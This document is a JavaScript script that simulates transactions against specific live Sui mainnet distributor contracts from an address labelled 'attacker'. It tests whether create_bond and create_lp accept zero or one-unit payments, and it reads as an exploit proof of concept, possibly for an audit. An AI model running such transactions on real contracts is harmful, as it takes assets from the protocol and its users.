import { SuiGraphQLClient } from '@mysten/sui/graphql';
import { Transaction } from '@mysten/sui/transactions';
import fs from 'fs';
const client=new SuiGraphQLClient({url:'https://graphql.mainnet.sui.io/graphql',network:'mainnet'});
const P='0xb54d7ab51ddc039aad8d603834543324a84f86e20e212de9d2c167986a864fd5';
const P4='0x9000afa7def7b448c8f118c87b0d46ec6ab9dc205bc43fefb14c8a006b6f6cee';
const SYS='0x8093842e5e27854915e5bf02140739c0d997cef1a130219f09a21e1c415ca1d8';
const SYS4='0x5d99b29a47b3d48e29e5041cd88c8d2a0f8e2bfb774a33e6f12206ba13195af0';
const SUI='0x0000000000000000000000000000000000000000000000000000000000000002::sui::SUI';
const USDC='0xdba34672e30cb065b1f93e3ab55318768fd6fef66c15942c9f7cb846e2f900e7::usdc::USDC';
const attacker='0x00000000000000000000000000000000000000000000000000000000000b54d1';
const cases=[
 {name:'b54d_SUI_6c04_zero_payment',ty:SUI,dist:'0x6c0442fd62b015ee92d6afdefcf2657699beec0b2a1778a9d69156c2fe889f43',coin:'zero'},
 {name:'b54d_USDC_ea3c_zero_payment',ty:USDC,dist:'0xea3cbf8ddecb7cd8f7ea2ee52b80d1a5a491e33edeac1e71441b3aca756e0293',coin:'zero'},
 {name:'b54d_SUI_6c04_one_mist_payment',ty:SUI,dist:'0x6c0442fd62b015ee92d6afdefcf2657699beec0b2a1778a9d69156c2fe889f43',coin:'split1'},
 {name:'b54d_SUI_6c04_280SUI_plus1_abort2',ty:SUI,dist:'0x6c0442fd62b015ee92d6afdefcf2657699beec0b2a1778a9d69156c2fe889f43',coin:'split280plus1'},
 {name:'final_0x9000_SUI_9be_sold_out',pkg:P4,fn:'create_lp',sys:SYS4,ty:SUI,dist:'0x9be134e97a55ba1c83d9887493837f68d9723a18a2f05fed570bbff91b3752b0',coin:'zero'},
 {name:'final_0x9000_USDC_9d72_sold_out',pkg:P4,fn:'create_lp',sys:SYS4,ty:USDC,dist:'0x9d7277bf6eb30db070413b799f8e2e7d8e610e2297f36436b0194d8cdbab4cac',coin:'zero'},
];
const out=[];
for(const c of cases){
 const tx=new Transaction(); tx.setSender(attacker);
 let coin;
 if(c.coin==='zero') coin=tx.moveCall({target:'0x2::coin::zero',typeArguments:[c.ty],arguments:[]});
 else if(c.coin==='split1') coin=tx.splitCoins(tx.gas,[tx.pure.u64(1n)]);
 else coin=tx.splitCoins(tx.gas,[tx.pure.u64(280000000001n)]);
 const pkg=c.pkg||P; const fn=c.fn||'create_bond';
 tx.moveCall({target:pkg+'::distributor::'+fn,typeArguments:[c.ty],arguments:[tx.object(c.sys||SYS),tx.object(c.dist),coin]});
 let r;
 try{ r=await client.simulateTransaction({transaction:tx,checksEnabled:true,doGasSelection:false,include:{effects:true,balanceChanges:true,events:true}}); }
 catch(e){ out.push({name:c.name,status:'exception',error:String(e?.message||e)}); continue; }
 if(r.$kind==='Transaction'){
  const t=r.Transaction;
  const owned=(t.objectChanges||t.effects?.changedObjects||[]).filter(o=>o.outputOwner?.AddressOwner).map(o=>({id:o.objectId,owner:o.outputOwner.AddressOwner,created:o.idOperation||o.idCreated}));
  out.push({name:c.name,status:'success',events:(t.events||[]).map(e=>e.json||e),balanceChanges:t.balanceChanges,ownedOut:owned});
 } else if(r.$kind==='FailedTransaction'){
  const f=r.FailedTransaction;
  out.push({name:c.name,status:'failed',error:f?.status?.error?.message||f?.effects?.status?.error?.message});
 } else out.push({name:c.name,status:'other',raw:JSON.stringify(r).slice(0,500)});
}
const cpRes=await fetch('https://graphql.mainnet.sui.io/graphql',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({query:'{ checkpoint { sequenceNumber timestamp digest } }'})});
const cp=(await cpRes.json()).data.checkpoint;
fs.writeFileSync(process.argv[2],JSON.stringify({checkpoint:cp,attacker,cases:out},null,1));
console.log(JSON.stringify({checkpoint:cp,cases:out.map(x=>({name:x.name,status:x.status,error:x.error,events:x.events,gasDelta:(x.balanceChanges||[]).filter(b=>b.coinType?.endsWith('::sui::SUI')&&b.owner?.AddressOwner===attacker).map(b=>b.amount)}))},null,1));
